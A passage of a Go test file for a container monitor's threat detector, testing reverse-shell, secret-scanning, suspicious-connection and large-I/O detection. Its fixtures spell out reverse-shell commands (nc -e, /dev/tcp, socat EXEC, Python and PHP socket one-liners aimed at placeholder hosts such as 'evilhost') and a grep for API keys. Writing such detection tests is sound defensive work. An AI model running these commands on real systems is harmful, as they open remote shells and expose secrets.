		{name: "renamed binary with a double-plus port", processes: []Process{argvProcess("x", "/tmp/x", "tcp:10.0.0.1:++4455", "exec:sh")}, wantCount: 0},
		{name: "renamed binary with a space after the keyword", processes: []Process{argvProcess("x", "/tmp/x", "tcp: 10.0.0.1:4455", "exec:sh")}, wantCount: 0},
		// A process can start with an empty argv[0]: the kernel process name
		// is then the only record of the program, and the arguments are read
		// as its own whatever that name is — even one that names no program.
		{name: "renamed socat with an empty argv[0]", processes: []Process{argvProcess("x", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "renamed socat listener with an empty argv[0]", processes: []Process{argvProcess("x", "", "tcp-listen:4444,reuseaddr", "exec:sh")}, wantCount: 1},
		{name: "renamed socat with an empty argv[0] and the EXEC: address first", processes: []Process{argvProcess("x", "", "exec:sh", "tcp:10.0.0.1:4444")}, wantCount: 1},
		{name: "nc -e with an empty argv[0]", processes: []Process{argvProcess("nc", "", "-e", "/bin/sh", "10.0.0.1", "4444")}, wantCount: 1},
		{name: "nc as the first argument after an empty argv[0]", processes: []Process{argvProcess("x", "", "nc", "-e", "/bin/sh", "10.0.0.1", "4444")}, wantCount: 1},
		{name: "a shell -c with an empty argv[0]", processes: []Process{argvProcess("sh", "", "-c", "nc -e /bin/sh 10.0.0.1 4444")}, wantCount: 1},
		{name: "a python one-liner with an empty argv[0]", processes: []Process{argvProcess("python3", "", "-c", "import socket;s=socket.socket()")}, wantCount: 1},
		{name: "an interactive shell with an empty argv[0]", processes: []Process{argvProcess("bash", "", "-i")}, wantCount: 1},
		// The empty-word scope does not depend on the kernel process name:
		// names that record no program — empty, a dash, a word the scope
		// skips as a wrapper — still read their arguments as the program's.
		{name: "empty argv[0] with no process name", processes: []Process{argvProcess("", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with a dash process name", processes: []Process{argvProcess("-", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with an env process name", processes: []Process{argvProcess("env", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with a time process name", processes: []Process{argvProcess("time", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with a nohup process name", processes: []Process{argvProcess("nohup", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with an if process name", processes: []Process{argvProcess("if", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with an assignment process name", processes: []Process{argvProcess("a=b", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with an eval process name", processes: []Process{argvProcess("eval", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		{name: "empty argv[0] with a busybox process name", processes: []Process{argvProcess("busybox", "", "tcp:10.0.0.1:4444", "exec:sh")}, wantCount: 1},
		// An empty argv[0] does not turn another program's arguments into
		// code: text that names an address stays benign.
		{name: "empty argv[0] with text naming a socat address", processes: []Process{argvProcess("logger", "", "worker started", "listening on tcp:localhost:8080")}, wantCount: 0},
		{name: "empty argv[0] with a spaced mention of a socat address", processes: []Process{argvProcess("notify-send", "", "deploy done", "tcp:api.example.com:443 is up")}, wantCount: 0},
		{name: "empty argv[0] echo text naming a socat address and an exec word", processes: []Process{argvProcess("echo", "", "deploy to tcp:h: 4455", "exec: done")}, wantCount: 0},
		{name: "empty argv[0] git text naming a socat address", processes: []Process{argvProcess("git", "", "commit", "-m", "tcp:h: 4455 exec:sh")}, wantCount: 0},

		// Loopback-only socat use is local tooling, not a reverse
		// shell: a command whose every network address is a literal loopback
		// one gives no alert. Anything the check cannot fully read — a
		// non-loopback or unreadable address, a listener without a loopback
		// bind=, an option or address form off the lists, a command that
		// starts a program — keeps the alert.
		{name: "socat to loopback", processes: []Process{{PID: 1, User: "1000", Command: `socat - TCP:127.0.0.1:3000`}}, wantCount: 0},
		{name: "socat to loopback as argv", processes: []Process{argvProcess("socat", "socat", "-", "TCP:127.0.0.1:3000")}, wantCount: 0},
		{name: "socat stdio to localhost", processes: []Process{argvProcess("socat", "socat", "STDIO", "tcp4-connect:localhost:80")}, wantCount: 0},
		{name: "socat to bracketed IPv6 loopback", processes: []Process{argvProcess("socat", "socat", "tcp6:[::1]:80", "-")}, wantCount: 0},
		{name: "socat udp to loopback", processes: []Process{argvProcess("socat", "socat", "udp:127.0.0.1:53", "-")}, wantCount: 0},
		{name: "socat loopback listener to loopback", processes: []Process{argvProcess("socat", "socat", "TCP-LISTEN:8080,bind=127.0.0.1,fork,reuseaddr", "TCP:127.0.0.1:3000")}, wantCount: 0},
		{name: "socat unix listener to loopback", processes: []Process{argvProcess("socat", "socat", "UNIX-LISTEN:/tmp/s,fork", "TCP:127.0.0.1:5432")}, wantCount: 0},
		{name: "socat with logging options to loopback", processes: []Process{argvProcess("socat", "socat", "-d", "-v", "-", "TCP:127.0.0.1:3000")}, wantCount: 0},
		{name: "socat with a timeout to loopback", processes: []Process{argvProcess("socat", "socat", "-t", "0.5", "-", "TCP:127.0.0.1:3000")}, wantCount: 0},
		{name: "socat to loopback in a shell payload", processes: []Process{argvProcess("sh", "sh", "-c", "socat - TCP:127.0.0.1:3000")}, wantCount: 0},
		{name: "socat to loopback in an eval wrapper", processes: []Process{argvProcess("bash", "bash", "-c", `eval 'socat - TCP:127.0.0.1:3000' < /dev/null`)}, wantCount: 0},
		{name: "socat to loopback with stderr merged", processes: []Process{argvProcess("sh", "sh", "-c", "socat - TCP:127.0.0.1:3000 2>&1")}, wantCount: 0},
		{name: "socat to a remote host", processes: []Process{argvProcess("socat", "socat", "-", "TCP:10.0.0.1:4444")}, wantCount: 1},
		{name: "socat listener without a bind", processes: []Process{argvProcess("socat", "socat", "TCP-LISTEN:8080,fork", "TCP:127.0.0.1:3000")}, wantCount: 1},
		{name: "socat listener bound to all interfaces", processes: []Process{argvProcess("socat", "socat", "TCP-LISTEN:8080,bind=0.0.0.0", "TCP:127.0.0.1:3000")}, wantCount: 1},
		{name: "socat listener with a remote bind among its binds", processes: []Process{argvProcess("socat", "socat", "TCP-LISTEN:80,bind=127.0.0.1,bind=10.0.0.1", "TCP:127.0.0.1:1")}, wantCount: 1},
		{name: "socat to a loopback-prefixed name", processes: []Process{argvProcess("socat", "socat", "-", "TCP:127.0.0.1.example.com:1")}, wantCount: 1},
		{name: "socat to a localhost-prefixed name", processes: []Process{argvProcess("socat", "socat", "-", "TCP:localhost.example.com:1")}, wantCount: 1},
		{name: "socat to a variable host", processes: []Process{argvProcess("socat", "socat", "-", "TCP:$H:1")}, wantCount: 1},
		{name: "socat with an address carrying a quote", processes: []Process{argvProcess("socat", "socat", "-", `TCP:"127.0.0.1":1`)}, wantCount: 1},
		{name: "socat with an EXEC: address beside a loopback one", processes: []Process{argvProcess("socat", "socat", "TCP:127.0.0.1:1", "EXEC:sh")}, wantCount: 1},
		{name: "socat with a third address", processes: []Process{argvProcess("socat", "socat", "-", "TCP:127.0.0.1:1", "TCP:10.0.0.1:1")}, wantCount: 1},
		{name: "socat with an option that takes a value", processes: []Process{argvProcess("socat", "socat", "-r", "/tmp/f", "-", "TCP:127.0.0.1:1")}, wantCount: 1},
		{name: "socat with an unlisted address option", processes: []Process{argvProcess("socat", "socat", "-", "TCP:127.0.0.1:1,setsockopt-string=1")}, wantCount: 1},
		{name: "socat to loopback and a remote command in one payload", processes: []Process{argvProcess("sh", "sh", "-c", "socat - TCP:127.0.0.1:3000; nc -e /bin/sh 10.0.0.1 4444")}, wantCount: 1},
		{name: "socat word with a kernel name that disagrees", processes: []Process{argvProcess("nc", "socat", "-", "TCP:127.0.0.1:1")}, wantCount: 1},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			threats := DetectReverseShells(tt.processes)
			if len(threats) != tt.wantCount {
				t.Errorf("DetectReverseShells() got %d threats, want %d", len(threats), tt.wantCount)
			}
		})
	}
}

// argvProcess builds a process the way the collector records one: Argv with
// its word boundaries and Command as the space-joined form.
func argvProcess(name string, argv ...string) Process {
	return Process{PID: 1, User: "1000", Name: name, Argv: argv, Command: strings.Join(argv, " ")}
}

// snapshotWith builds a minimal MonitorSnapshot carrying a single process with
// the given command line, so Analyze() runs the reverse-shell path over it.
func snapshotWith(command string) MonitorSnapshot {
	return MonitorSnapshot{
		Timestamp: time.Unix(0, 0),
		Processes: ProcessStats{
			Available: true,
			Processes: []Process{{PID: 4242, User: "1000", Command: command}},
		},
	}
}

func reverseShellThreats(threats []ThreatEvent) []ThreatEvent {
	var out []ThreatEvent
	for _, t := range threats {
		if t.Category == "process" && t.Title == "Reverse shell detected" {
			out = append(out, t)
		}
	}
	return out
}

// TestReverseShellLoopbackLevels verifies the loopback exemption through
// Analyze: a loopback-only socat emits no event, a remote endpoint stays
// CRITICAL.
func TestReverseShellLoopbackLevels(t *testing.T) {
	d := NewDetector(0, 0)
	if got := reverseShellThreats(d.Analyze(snapshotWith(`socat - TCP:127.0.0.1:3000`))); len(got) != 0 {
		t.Errorf("loopback-only socat must not alert, got %d events", len(got))
	}
	remote := reverseShellThreats(d.Analyze(snapshotWith(`socat - TCP:10.0.0.1:4444`)))
	if len(remote) != 1 || remote[0].Level != ThreatLevelCritical {
		t.Errorf("remote socat must stay CRITICAL, got %+v", remote)
	}
}

// TestReverseShellOneLinerPolicy verifies the #842 knob: the interpreter
// one-liner class (python -c, perl -e, ...) can be downgraded/disabled, while
// the unambiguous class (nc -e, /dev/tcp/, ...) always stays critical.
func TestReverseShellOneLinerPolicy(t *testing.T) {
	// A PURE interpreter one-liner: matches `python3 -c` and carries a network
	// indicator (a host:port endpoint) but NO unambiguous socket indicator, so
	// it is genuinely the downgradeable one-liner class.
	oneLinerCmd := `python3 -c __import__('pty').spawn('/bin/bash') # 10.0.0.1:4444`
	// An unambiguous reverse shell — must stay critical under every policy.
	strongCmd := `nc -e /bin/bash 192.168.1.100 4444`
	// A one-liner that ALSO carries an unambiguous indicator (socket.socket).
	// The knob must NEVER downgrade this: the strong class wins over the
	// co-occurring one-liner match (code-review #842).
	mixedCmd := `python3 -c import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444))`
	// php -R matches the `php -r` one-liner head and carries fsockopen.
	phpLineCmd := `php -R $s=fsockopen("evilhost",4444);exec("/bin/sh -i <&3 >&3");`

	tests := []struct {
		policy       string
		wantOneLiner ThreatLevel // "" means "no event emitted"
	}{
		{"critical", ThreatLevelCritical},
		{"", ThreatLevelCritical},         // empty → safe default
		{"CRITICAL", ThreatLevelCritical}, // case-insensitive
		{"bogus", ThreatLevelCritical},    // unknown → safe default
		{"warn", ThreatLevelWarning},
		{"off", ""},
	}

	for _, tt := range tests {
		t.Run("policy="+tt.policy, func(t *testing.T) {
			d := NewDetector(0, 0).WithReverseShellOneLinerPolicy(tt.policy)

			// Pure one-liner class: follows the policy.
			got := reverseShellThreats(d.Analyze(snapshotWith(oneLinerCmd)))
			if tt.wantOneLiner == "" {
				if len(got) != 0 {
					t.Errorf("policy %q: expected one-liner suppressed, got %d events (level %q)",
						tt.policy, len(got), got[0].Level)
				}
			} else {
				if len(got) != 1 {
					t.Fatalf("policy %q: expected 1 one-liner event, got %d", tt.policy, len(got))
				}
				if got[0].Level != tt.wantOneLiner {
					t.Errorf("policy %q: one-liner level = %q, want %q", tt.policy, got[0].Level, tt.wantOneLiner)
				}
			}

			// Strong class is never affected by the knob.
			strong := reverseShellThreats(d.Analyze(snapshotWith(strongCmd)))
			if len(strong) != 1 || strong[0].Level != ThreatLevelCritical {
				t.Errorf("policy %q: unambiguous reverse shell must stay CRITICAL, got %+v", tt.policy, strong)
			}

			// A one-liner that also carries a strong indicator must stay CRITICAL
			// under EVERY policy — the knob must not open a blind spot for a real
			// reverse shell that happens to invoke an interpreter.
			for _, cmd := range []string{mixedCmd, phpLineCmd} {
				mixed := reverseShellThreats(d.Analyze(snapshotWith(cmd)))
				if len(mixed) != 1 || mixed[0].Level != ThreatLevelCritical {
					t.Errorf("policy %q: one-liner carrying a strong indicator must stay CRITICAL, got %+v", tt.policy, mixed)
				}
				if len(mixed) == 1 && mixed[0].Evidence.Process.Class != ReverseShellClassStrong {
					t.Errorf("policy %q: %q should be classified STRONG, got class %q",
						tt.policy, cmd, mixed[0].Evidence.Process.Class)
				}
			}
		})
	}
}

func TestIsNetworkRelated(t *testing.T) {
	tests := []struct {
		name string
		cmd  string
		want bool
	}{
		// Benign colons that previously tripped the bare-':' check (issue #842).
		{"PATH separator", `export path=/usr/local/bin:/usr/bin:/bin && python3 -c print(1)`, false},
		{"json/dict literal", `python3 -c print({"ok": true})`, false},
		{"log-style colon", `python3 -c print("hello: world")`, false},
		{"time literal", `php -r echo date("h:i:s");`, false},
		// Genuine network indicators.
		{"socket keyword", `python3 -c import socket`, true},
		{"tcp keyword", `socat tcp4:host:4444 exec:/bin/sh`, true},
		{"udp keyword", `nc -u 1.2.3.4 53`, true},
		// A bare "connect" with no socket keyword / IP / host:port is NOT a
		// network indicator — flagging it re-opened #842 for db.connect() etc.
		{"bare connect no endpoint", `python3 -c engine.connect()`, false},
		{"connect with host:port", `python3 -c x("evil.example.com:4444")`, true},
		{"bare ipv4", `nc -e /bin/bash 192.168.1.100 4444`, true},
		{"ipv4 host:port", `bash -i >& /dev/tcp/10.0.0.1/4444`, true},
		{"dotted hostname:port", `curl evil.example.com:4444`, true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := isNetworkRelated(strings.ToLower(tt.cmd)); got != tt.want {
				t.Errorf("isNetworkRelated(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestDetectEnvScanning(t *testing.T) {
	tests := []struct {
		name      string
		processes []Process
		wantCount int
	}{
		{
			name: "detect env command",
			processes: []Process{
				{PID: 1234, User: "root", Command: "env", EnvAccess: true},
			},
			wantCount: 1,
		},
		{
			name: "detect grep for secrets",
			processes: []Process{
				{PID: 1234, User: "root", Command: "grep -r API_KEY", EnvAccess: true},
			},
			wantCount: 1,
		},
		{
			name: "normal processes",
			processes: []Process{
				{PID: 1234, User: "root", Command: "bash", EnvAccess: false},
			},
			wantCount: 0,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			threats := DetectEnvScanning(tt.processes)
			if len(threats) != tt.wantCount {
				t.Errorf("DetectEnvScanning() got %d threats, want %d", len(threats), tt.wantCount)
			}
		})
	}
}

func TestCheckSuspicious(t *testing.T) {
	tests := []struct {
		name         string
		conn         Connection
		mode         config.NetworkMode
		allowedCIDRs []string
		wantReason   string
	}{
		{
			name: "RFC1918 private address with network restrictions",
			conn: Connection{
				LocalAddr:  "10.47.62.50:12345",
				RemoteAddr: "192.168.1.100:4444",
				State:      "ESTABLISHED",
			},
			mode:         config.NetworkModeAllowlist,
			allowedCIDRs: []string{"8.8.8.8/32"},
			wantReason:   "Private address",
		},
		{
			name: "suspicious port on public IP",
			conn: Connection{
				LocalAddr:  "10.47.62.50:12345",
				RemoteAddr: "203.0.113.1:4444",
				State:      "ESTABLISHED",
			},
			mode:         config.NetworkModeOpen,
			allowedCIDRs: []string{},
			wantReason:   "Suspicious port: 4444",
		},
		{
			name: "metadata endpoint",
			conn: Connection{
				LocalAddr:  "10.47.62.50:12345",
				RemoteAddr: "169.254.169.254:80",
				State:      "ESTABLISHED",
			},
			mode:         config.NetworkModeOpen,
			allowedCIDRs: []string{},
			wantReason:   "Cloud metadata endpoint access",
		},
		{
			name: "normal connection",
			conn: Connection{
				LocalAddr:  "10.47.62.50:12345",
				RemoteAddr: "52.84.142.12:443",
				State:      "ESTABLISHED",
			},
			mode:         config.NetworkModeOpen,
			allowedCIDRs: []string{},
			wantReason:   "",
		},
		{
			name: "listen socket",
			conn: Connection{
				LocalAddr:  "0.0.0.0:22",
				RemoteAddr: "0.0.0.0:0",
				State:      "LISTEN",
			},
			mode:         config.NetworkModeOpen,
			allowedCIDRs: []string{},
			wantReason:   "",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			reason := checkSuspicious(tt.conn, tt.mode, tt.allowedCIDRs, nil, nil, nil)
			if (reason != "") != (tt.wantReason != "") {
				t.Errorf("checkSuspicious() reason = %q, want %q", reason, tt.wantReason)
			}
			if tt.wantReason != "" && !strings.Contains(reason, tt.wantReason) {
				t.Errorf("checkSuspicious() reason = %q, want to contain %q", reason, tt.wantReason)
			}
		})
	}
}

func TestDetectLargeReads(t *testing.T) {
	tests := []struct {
		name       string
		stats      FilesystemStats
		threshold  float64
		wantThreat bool
	}{
		{
			name: "large read exceeds threshold",
			stats: FilesystemStats{
				Available:        true,
				TotalReadMB:      100.0,
				ReadRateMBPerSec: 50.0,
			},
			threshold:  50.0,
			wantThreat: true,
		},
		{
			name: "normal read below threshold",
			stats: FilesystemStats{
				Available:        true,
				TotalReadMB:      10.0,
				ReadRateMBPerSec: 5.0,
			},
			threshold:  50.0,
			wantThreat: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			threat := DetectLargeReads(tt.stats, tt.threshold, 0)
			if (threat != nil) != tt.wantThreat {
				t.Errorf("DetectLargeReads() threat = %v, want threat = %v", threat != nil, tt.wantThreat)
			}
		})
	}
}

func TestDetectLargeWrites(t *testing.T) {
	tests := []struct {
		name          string
		stats         FilesystemStats
		threshold     float64
		rateThreshold float64
		wantThreat    bool
	}{
		{
			name: "large write exceeds threshold",
			stats: FilesystemStats{
				Available:         true,
				TotalWriteMB:      100.0,
				WriteRateMBPerSec: 50.0,
			},
			threshold:     50.0,
			rateThreshold: 0,
			wantThreat:    true,
		},
		{
			name: "normal write below threshold",
			stats: FilesystemStats{
				Available:         true,
				TotalWriteMB:      10.0,
				WriteRateMBPerSec: 5.0,
			},
			threshold:     50.0,
			rateThreshold: 0,
			wantThreat:    false,
		},
		{
			name: "write rate exceeds threshold",
			stats: FilesystemStats{
				Available:         true,
				TotalWriteMB:      10.0,
				WriteRateMBPerSec: 100.0,
			},
			threshold:     50.0,
			rateThreshold: 50.0,
			wantThreat:    true,
		},
		{
			name: "write rate below threshold",
			stats: FilesystemStats{
				Available:         true,
				TotalWriteMB:      10.0,
				WriteRateMBPerSec: 10.0,
			},
			threshold:     50.0,
			rateThreshold: 50.0,
			wantThreat:    false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			threat := DetectLargeWrites(tt.stats, tt.threshold, tt.rateThreshold)
			if (threat != nil) != tt.wantThreat {
				t.Errorf("DetectLargeWrites() threat = %v, want threat = %v", threat != nil, tt.wantThreat)
			}
		})
	}
}

func TestDetectorAnalyzeWriteThreats(t *testing.T) {
	// Test that Analyze() detects large writes
	detector := NewDetector(50.0, 0)

	snapshot := MonitorSnapshot{
		Filesystem: FilesystemStats{
			Available:         true,
			TotalWriteMB:      100.0,
			WriteRateMBPerSec: 50.0,
		},
	}

	threats := detector.Analyze(snapshot)

	// Should find a write threat
	var foundWriteThreat bool
	for _, threat := range threats {
		if threat.Category == "filesystem" && strings.Contains(threat.Title, "write") {
			foundWriteThreat = true
			break
		}
	}

	if !foundWriteThreat {
		t.Error("Analyze() should detect large write threat")
	}
}

func TestDetectorAnalyzeIOThreatScope(t *testing.T) {
	detector := NewDetector(50.0, 0)
	tests := []struct {
		device string
		want   []string
	}{
		{"252:1", []string{"Large workspace read detected", "Large workspace write detected"}},
		{"", []string{"Large container I/O read detected", "Large container I/O write detected"}},
	}
	for _, tt := range tests {
		threats := detector.Analyze(MonitorSnapshot{Filesystem: FilesystemStats{
			Available:       true,
			WorkspaceDevice: tt.device,
			TotalReadMB:     100,
			TotalWriteMB:    100,
		}})
		var got []string
		for _, threat := range threats {
			if threat.Category == "filesystem" {
				got = append(got, threat.Title)
			}
		}
		if strings.Join(got, ",") != strings.Join(tt.want, ",") {
			t.Errorf("device %q: titles = %q, want %q", tt.device, got, tt.want)
		}
	}
}

// TestDetectorIOStartupWindow covers the start-up I/O window: it opens on the
// baseline sample, suppresses large read and write threats while open, closes
// at the first quiet interval or at the cap, and detection is unchanged
// before it opens and after it closes.
func TestDetectorIOStartupWindow(t *testing.T) {
	t0 := time.Now()
	readTitle := "Large container I/O read detected"
	writeTitle := "Large container I/O write detected"

	type step struct {
		at   time.Duration
		fs   FilesystemStats
		want []string
	}
	capSteps := func() []step {
		steps := []step{{0, FilesystemStats{Available: true, baseline: true}, nil}}
		for at := 2 * time.Second; at <= 28*time.Second; at += 2 * time.Second {
			steps = append(steps, step{at, FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}, nil})
		}
		return append(steps, step{30 * time.Second, FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}, []string{readTitle}})
	}

	tests := []struct {
		name  string
		steps []step
	}{
		{
			name: "read burst suppressed until a quiet interval closes the window",
			steps: []step{
				{0, FilesystemStats{Available: true, baseline: true}, nil},
				{2 * time.Second, FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}, nil},
				{4 * time.Second, FilesystemStats{Available: true}, nil},
				{6 * time.Second, FilesystemStats{Available: true, TotalReadMB: 60, ReadRateMBPerSec: 30}, []string{readTitle}},
			},
		},
		{
			name: "write burst suppressed until a quiet interval closes the window",
			steps: []step{
				{0, FilesystemStats{Available: true, baseline: true}, nil},
				{2 * time.Second, FilesystemStats{Available: true, TotalWriteMB: 134, WriteRateMBPerSec: 67}, nil},
				{4 * time.Second, FilesystemStats{Available: true}, nil},
				{6 * time.Second, FilesystemStats{Available: true, TotalWriteMB: 60, WriteRateMBPerSec: 30}, []string{writeTitle}},
			},
		},
		{
			name: "a rate-only threat follows the same window",
			steps: []step{
				{0, FilesystemStats{Available: true, baseline: true}, nil},
				{400 * time.Millisecond, FilesystemStats{Available: true, TotalReadMB: 12.5, ReadRateMBPerSec: 31.4}, nil},
				{2400 * time.Millisecond, FilesystemStats{Available: true}, nil},
				{4400 * time.Millisecond, FilesystemStats{Available: true, TotalReadMB: 21, ReadRateMBPerSec: 11.2}, []string{readTitle}},
			},
		},
		{
			name:  "the window closes at the cap and reports",
			steps: capSteps(),
		},
		{
			name: "a write burst keeps the window open for a later read",
			steps: []step{
				{0, FilesystemStats{Available: true, baseline: true}, nil},
				{2 * time.Second, FilesystemStats{Available: true, TotalWriteMB: 400, WriteRateMBPerSec: 200}, nil},
				{4 * time.Second, FilesystemStats{Available: true, TotalReadMB: 60, ReadRateMBPerSec: 30}, nil},
				{6 * time.Second, FilesystemStats{Available: true}, nil},
				{8 * time.Second, FilesystemStats{Available: true, TotalReadMB: 60, ReadRateMBPerSec: 30}, []string{readTitle}},
			},
		},
		{
			name: "without a baseline sample detection is immediate",
			steps: []step{
				{0, FilesystemStats{Available: true, TotalReadMB: 100, ReadRateMBPerSec: 100}, []string{readTitle}},
			},
		},
		{
			name: "an unavailable sample keeps the window",
			steps: []step{
				{0, FilesystemStats{Available: true, baseline: true}, nil},
				{2 * time.Second, FilesystemStats{Available: false}, nil},
				{4 * time.Second, FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}, nil},
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			d := NewDetector(50, 10)
			for _, s := range tt.steps {
				threats := d.Analyze(MonitorSnapshot{Timestamp: t0.Add(s.at), Filesystem: s.fs})
				var got []string
				for _, threat := range threats {
					if threat.Category == "filesystem" {
						got = append(got, threat.Title)
					}
				}
				if strings.Join(got, ",") != strings.Join(s.want, ",") {
					t.Errorf("at +%v: titles = %q, want %q", s.at, got, s.want)
				}
			}
		})
	}
}

// WithIOStartupWindow(false) keeps detection at full strength from the first
// interval: a `coi run` command has no tool start-up I/O to excuse.
func TestDetectorIOStartupWindowOff(t *testing.T) {
	d := NewDetector(50, 10).WithIOStartupWindow(false)
	t0 := time.Now()
	d.Analyze(MonitorSnapshot{Timestamp: t0, Filesystem: FilesystemStats{Available: true, baseline: true}})
	threats := d.Analyze(MonitorSnapshot{Timestamp: t0.Add(2 * time.Second), Filesystem: FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}})
	var got []string
	for _, threat := range threats {
		if threat.Category == "filesystem" {
			got = append(got, threat.Title)
		}
	}
	if strings.Join(got, ",") != "Large container I/O read detected" {
		t.Errorf("filesystem threats = %q, want the read threat at once", got)
	}
}

// The daemon opens the start-up window only when its config says a tool
// starts right after the monitor: the `coi run` command path (flag off)
// reports a large read from its first interval.
func TestStartDaemonIOStartupWindow(t *testing.T) {
	for _, tc := range []struct {
		window bool
		want   int
	}{{false, 1}, {true, 0}} {
		d, err := StartDaemon(t.Context(), DaemonConfig{
			ContainerName:        "c1",
			PollInterval:         time.Hour, // the loop must not poll during the test
			AuditLogPath:         filepath.Join(t.TempDir(), "c1.jsonl"),
			FileReadThresholdMB:  50,
			FileReadRateMBPerSec: 10,
			IOStartupWindow:      tc.window,
		})
		if err != nil {
			t.Fatalf("IOStartupWindow=%v: StartDaemon: %v", tc.window, err)
		}
		t0 := time.Now()
		d.detector.Analyze(MonitorSnapshot{Timestamp: t0, Filesystem: FilesystemStats{Available: true, baseline: true}})
		threats := d.detector.Analyze(MonitorSnapshot{Timestamp: t0.Add(2 * time.Second), Filesystem: FilesystemStats{Available: true, TotalReadMB: 400, ReadRateMBPerSec: 200}})
		d.Stop()
		got := 0
		for _, threat := range threats {
			if threat.Category == "filesystem" {
				got++
			}
		}
		if got != tc.want {
			t.Errorf("IOStartupWindow=%v: filesystem threats = %d, want %d", tc.window, got, tc.want)
		}
	}
}
